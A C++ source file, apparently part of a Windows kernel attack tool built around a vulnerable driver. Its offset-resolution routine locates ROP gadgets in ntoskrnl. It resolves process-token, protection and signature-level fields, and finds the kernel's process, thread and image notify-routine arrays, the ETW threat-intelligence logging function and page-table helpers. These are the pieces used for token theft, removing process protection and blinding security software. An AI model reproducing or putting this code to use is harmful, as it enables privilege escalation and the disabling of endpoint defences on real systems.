#include "offsets.h"
#include "global.h"
#include <stdio.h>
#include "NtoskrnlStructs.hpp"
#include "GadgetEngine.h"

#define RESOLVE_FIELD(struct_name, field_name, target_var) \
    if (!ResolveField(struct_name, field_name, offsets.target_var)) { \
        printf("[!] Failed to resolve " struct_name "->" field_name "\n"); \
        return false; \
    }

#define RESOLVE_SYM(name, target_var) \
    if (auto sym = GetSymbolInfo(ctx, name)) { \
        offsets.target_var = sym->rva; \
        printf("[+] " name " : 0x%llx\n", sym->rva); \
    } else { \
        printf("[!] Failed to resolve symbol: " name "\n"); \
        return false; \
    }

bool initoffset(VulnerableDriver &driver, kerneloffsets & offsets, bool rop) {
    printf("[*] Initializing Dynamic Offset Engine...\n");


    ImageMapping img{};
    if (!MapImageFile(kDefaultNtosPath, img)) return false;



    if (rop) {
        printf("Initializating rop gadget finder...\n");
        if (offsets.GADGET_ret) {
            printf("already initialized.\n");
            return true;
        }
        auto GetGadget = [&](const std::string& query, ULONG64& target, bool needRet) {
            auto hits = FindGadgetByText(img, query, needRet);
            if (!hits.empty()) {
                target = hits[0]; // Grab the first valid hit
                printf("[+] Gadget ('%s') = 0x%llx\n", query.c_str(), target);
            }
            };

        GetGadget("pop rcx ; ret", offsets.GADGET_pop_rcx_ret, true);
        GetGadget("pop rdx ; ret", offsets.GADGET_pop_rdx_ret, true);
        GetGadget("pop rax ; ret", offsets.GADGET_pop_rax_ret, true);
        GetGadget("jmp rax", offsets.GADGET_jmp_rax, false);
        GetGadget("ret", offsets.GADGET_ret, false);
        return true;
    }
    ntstructs::NtoskrnlStructWalker w;
    w.Initialize();

    SymbolContext ctx{};
    InitializeSymbols(kDefaultNtosPath, GetSymbolPath(), ctx);

    auto ResolveField = [&](const char* structName, const char* fieldName, ULONG64& target) -> bool {
        auto field = w.GetField(structName, fieldName);
        if (field) { target = field->offset; return true; }
        return false;
        };



    RESOLVE_FIELD("_EPROCESS", "ActiveProcessLinks", EP_ActiveProcessLinks);
    RESOLVE_FIELD("_EPROCESS", "UniqueProcessId", EP_UniqueProcessId);
    RESOLVE_FIELD("_EPROCESS", "ThreadListHead", EP_ThreadListHead);
    RESOLVE_FIELD("_EPROCESS", "Token", EP_Token);
    RESOLVE_FIELD("_ETHREAD", "ThreadListEntry", ET_ThreadListEntry);
    RESOLVE_FIELD("_ETHREAD", "Cid", ET_Cid);
    RESOLVE_FIELD("_KTHREAD", "StackBase", KT_StackBase);
    RESOLVE_FIELD("_EPROCESS", "Protection", EP_PS_PROTECTION);
    RESOLVE_FIELD("_EPROCESS", "SignatureLevel", EP_SignatureLevel);
    RESOLVE_FIELD("_KTHREAD", "SuspendCount", KT_SuspendCount);




    RESOLVE_SYM("KiApcInterrupt", KiApcInterruptBase);
    RESOLVE_SYM("PsInitialSystemProcess", PsInitialSystemProcess);
    RESOLVE_SYM("PsSuspendProcess", PsSuspendProcess);
    RESOLVE_SYM("KeServiceDescriptorTable", KeServiceDescriptorTable);
    RESOLVE_SYM("PsSetCreateProcessNotifyRoutine", PsSetCreateProcessNotifyRoutine);
    RESOLVE_SYM("PsResumeProcess", PsResumeProcess);
    RESOLVE_SYM("ZwTerminateThread", ZwTerminateThreadOffset);
    RESOLVE_SYM("MiGetPteAddress", MiGetPteAddress);
    RESOLVE_SYM("PsLoadedModuleList", PsLoadedModuleList);
    RESOLVE_SYM("PspCreateProcessNotifyRoutine", PspCreateProcessNotifyRoutine);
    RESOLVE_SYM("PspCreateThreadNotifyRoutine", PspCreateThreadNotifyRoutine);
    RESOLVE_SYM("PspLoadImageNotifyRoutine", PspLoadImageNotifyRoutine);
    RESOLVE_SYM("KeBugCheckCallbackListHead", KeBugCheckCallbackListHead);
    RESOLVE_SYM("IopNotifyShutdownQueueHead", IopNotifyShutdownQueueHead);
    RESOLVE_SYM("EtwTiLogReadWriteVm", EtwTiLogReadWriteVm);


    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    FARPROC stub = GetProcAddress(ntdll, "NtSetQuotaInformationFile");
    uint32_t sysno = *(uint32_t*)((uint8_t*)stub + 4);
    offsets.Syscall_NtSetQuotaInformationFile = sysno;
    printf("[+] NtSetQuotaInformationFile Syscall Index: 0x%x\n", sysno);


    UINT64 ntso = getkrnlbase(driver, offsets, "ntoskrnl.exe");
    offsets.NTOSKRNLbase = ntso;
    printf("[+] ntoskrnl base at: %llx", ntso);



    // Cleanup
    UnmapImageFile(img);
    SymCleanup(ctx.process);

    printf("\n[:0]= Everything dynamic and good !!! \n");
    return true;
}